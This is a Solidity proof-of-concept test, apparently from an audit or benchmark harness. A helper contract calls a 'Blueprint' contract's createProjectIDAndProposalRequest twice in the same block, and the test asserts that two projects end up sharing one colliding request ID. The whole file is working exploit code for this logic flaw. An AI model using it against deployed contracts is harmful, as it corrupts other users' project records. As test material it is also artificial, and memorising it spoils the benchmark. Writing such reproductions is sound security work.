// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintCollision_185_L00_r1 {
    function createProjectIDAndProposalRequest(
        bytes32 projectId,
        string calldata base64RecParam,
        string calldata serverURL
    ) external returns (bytes32 requestID);
}

contract CollisionHelper_185_L00_r1 {
    IBlueprintCollision_185_L00_r1 public bp;
    bytes32 public requestId1;
    bytes32 public requestId2;

    constructor(address _bp) {
        bp = IBlueprintCollision_185_L00_r1(_bp);
    }

    function callTwice(
        bytes32 projectId1,
        bytes32 projectId2,
        string calldata base64RecParam,
        string calldata serverURL
    ) external {
        requestId1 = bp.createProjectIDAndProposalRequest(projectId1, base64RecParam, serverURL);
        requestId2 = bp.createProjectIDAndProposalRequest(projectId2, base64RecParam, serverURL);
    }
}

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);
        CollisionHelper_185_L00_r1 helper = new CollisionHelper_185_L00_r1(address(blueprint));
        vm.stopPrank();

        _attacker(address(helper));

        bytes32 projectId1 = keccak256("collision-project-1");
        bytes32 projectId2 = keccak256("collision-project-2");
        string memory base64RecParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        vm.prank(attacker);
        helper.callTwice(projectId1, projectId2, base64RecParam, serverURL);

        bytes32 r1 = helper.requestId1();
        bytes32 r2 = helper.requestId2();

        assertEq(r1, r2, "same-block requestID collision did not occur");
        assertEq(blueprint.getLatestProposalRequestID(address(helper)), r1, "latest requestID mismatch");

        (, bytes32 stored1,) = blueprint.getProjectInfo(projectId1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(projectId2);
        assertEq(stored1, stored2, "projects do not share colliding requestID");
    }
}
